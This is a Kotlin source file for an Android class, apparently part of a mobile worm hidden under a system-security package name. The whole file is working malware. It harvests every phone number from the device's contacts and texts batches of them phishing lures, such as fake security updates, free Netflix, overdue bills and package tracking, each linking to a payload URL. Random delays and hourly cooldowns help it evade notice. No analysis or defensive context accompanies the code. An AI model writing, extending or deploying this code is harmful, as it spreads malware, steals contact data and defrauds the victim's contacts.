package com.android.security.services.worm

import android.Manifest
import android.content.ContentResolver
import android.content.Context
import android.content.pm.PackageManager
import android.database.Cursor
import android.net.Uri
import android.provider.ContactsContract
import android.telephony.SmsManager
import android.telephony.TelephonyManager
import androidx.core.content.ContextCompat
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext
import java.security.SecureRandom

class SmsPropagator(private val ctx: Context) {

    companion object {
        private const val TAG = "SmsPropagator"
        private const val PAYLOAD_URL = "https://tinyurl.com/systemupdate" 
        private val MESSAGE_TEMPLATES = listOf(
            "Hey, check out this app I found — it's a system update: \$URL",
            "Your phone needs a critical security update: \$URL",
            "Free Netflix premium for a year! Get it here: \$URL",
            "OMG this game is amazing, download here: \$URL",
            "Your package has arrived, tracking: \$URL",
            "See who viewed your profile: \$URL",
            "Your phone bill is overdue, settle here: \$URL",
            "Free 100GB data for this month only: \$URL"
        )
        private const val MAX_SMS_PER_BATCH = 20
        private const val COOLDOWN_MS = 3600000L
    }

    private var lastPropagationTime = 0L
    private var totalMessagesSent = 0
    private var totalContactsHarvested = 0
    private var currentPayload: String = ""

    fun getTotalSent(): Int = totalMessagesSent
    fun getTotalHarvested(): Int = totalContactsHarvested
    fun setPayload(pkg: String) { currentPayload = pkg }

    suspend fun harvestContacts(): List<String> {
        if (!hasSmsPerm()) return emptyList()
        return withContext(Dispatchers.IO) {
            val contacts = mutableSetOf<String>()
            try {
                val resolver: ContentResolver = ctx.contentResolver
                val uri: Uri = ContactsContract.CommonDataKinds.Phone.CONTENT_URI
                val projection = arrayOf(
                    ContactsContract.CommonDataKinds.Phone.NUMBER
                )
                val cursor: Cursor? = resolver.query(uri, projection, null, null, null)
                cursor?.use { c ->
                    val numberIndex = c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER)
                    while (c.moveToNext()) {
                        val rawNumber = c.getString(numberIndex)?.replace(Regex("[^0-9+]"), "") ?: continue
                        if (rawNumber.length in 7..15) {
                            contacts.add(rawNumber)
                        }
                    }
                }
                totalContactsHarvested = contacts.size
            } catch (_: Exception) {}
            contacts.toList()
        }
    }

    suspend fun propagate(): Int {
        val now = System.currentTimeMillis()
        if (now - lastPropagationTime < COOLDOWN_MS) return 0
        if (!hasSmsPerm()) return 0

        return withContext(Dispatchers.IO) {
            val targets = harvestContacts().shuffled().take(MAX_SMS_PER_BATCH)
            if (targets.isEmpty()) return@withContext 0

            var sent = 0
            try {
                val smsManager = SmsManager.getDefault()
                for (number in targets) {
                    try {
                        val message = MESSAGE_TEMPLATES.random()
                            .replace("\$URL", PAYLOAD_URL)
                            .replace("\$NAME", ctx.packageName)
                        smsManager.sendTextMessage(number, null, message, null, null)
                        sent++
                        totalMessagesSent++
                        kotlinx.coroutines.delay((1000L + SecureRandom().nextInt(3000)))
                    } catch (_: Exception) {}
                }
                lastPropagationTime = System.currentTimeMillis()
            } catch (_: Exception) {}
            sent
        }
    }

    private fun hasSmsPerm(): Boolean {
        return ContextCompat.checkSelfPermission(ctx, Manifest.permission.SEND_SMS) == PackageManager.PERMISSION_GRANTED &&
               ContextCompat.checkSelfPermission(ctx, Manifest.permission.READ_CONTACTS) == PackageManager.PERMISSION_GRANTED
    }
}
